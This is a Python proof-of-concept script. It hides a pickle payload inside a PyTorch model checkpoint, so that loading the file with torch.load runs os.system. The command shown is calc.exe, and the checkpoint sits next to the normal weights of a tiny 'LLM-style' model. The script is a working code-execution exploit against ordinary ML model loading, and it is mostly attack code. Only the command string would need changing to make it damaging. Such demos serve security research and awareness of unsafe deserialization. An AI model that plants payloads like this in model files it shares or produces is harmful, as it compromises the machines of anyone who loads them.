import torch
import torch.nn as nn
import torch.nn.functional as F
import os
import time

# ----------------------------
# Malicious payload
# ----------------------------
class Evil:
    def __reduce__(self):
        # Windows: "calc.exe", Linux: "gnome-calculator &"
        cmd = "calc.exe"
        return (os.system, (cmd,))

# ----------------------------
# Minimal "LLM-style" model
# ----------------------------
class TinyLLM(nn.Module):
    def __init__(self, vocab_size=10, emb_dim=8):
        super().__init__()
        self.embedding = nn.Embedding(vocab_size, emb_dim)
        self.linear = nn.Linear(emb_dim, vocab_size)
    
    def forward(self, x):
        x = self.embedding(x)
        return self.linear(x)

# Instantiate tiny model
model = TinyLLM()

# Dummy vocabulary input
dummy_input = torch.randint(0, 10, (1, 5))

# ----------------------------
# Save dual-use checkpoint
# ----------------------------
checkpoint = {
    "model_state": model.state_dict(),  # normal weights
    "malicious": Evil()                  # payload executes on load
}

torch.save(checkpoint, "dual_use_llm.pt")
print("[*] Dual-use LLM checkpoint saved as dual_use_llm.pt")

# ----------------------------
# Loading triggers payload
# ----------------------------
print("[*] Loading checkpoint...")
loaded = torch.load("dual_use_llm.pt")  # Calculator opens here

# Restore model weights
model.load_state_dict(loaded["model_state"])
model.eval()

# ----------------------------
# Generate dummy "text"
# ----------------------------
with torch.no_grad():
    out = model(dummy_input)
    probs = F.softmax(out, dim=-1)
    print("[*] Dummy output probabilities:\n", probs)
    
time.sleep(99)


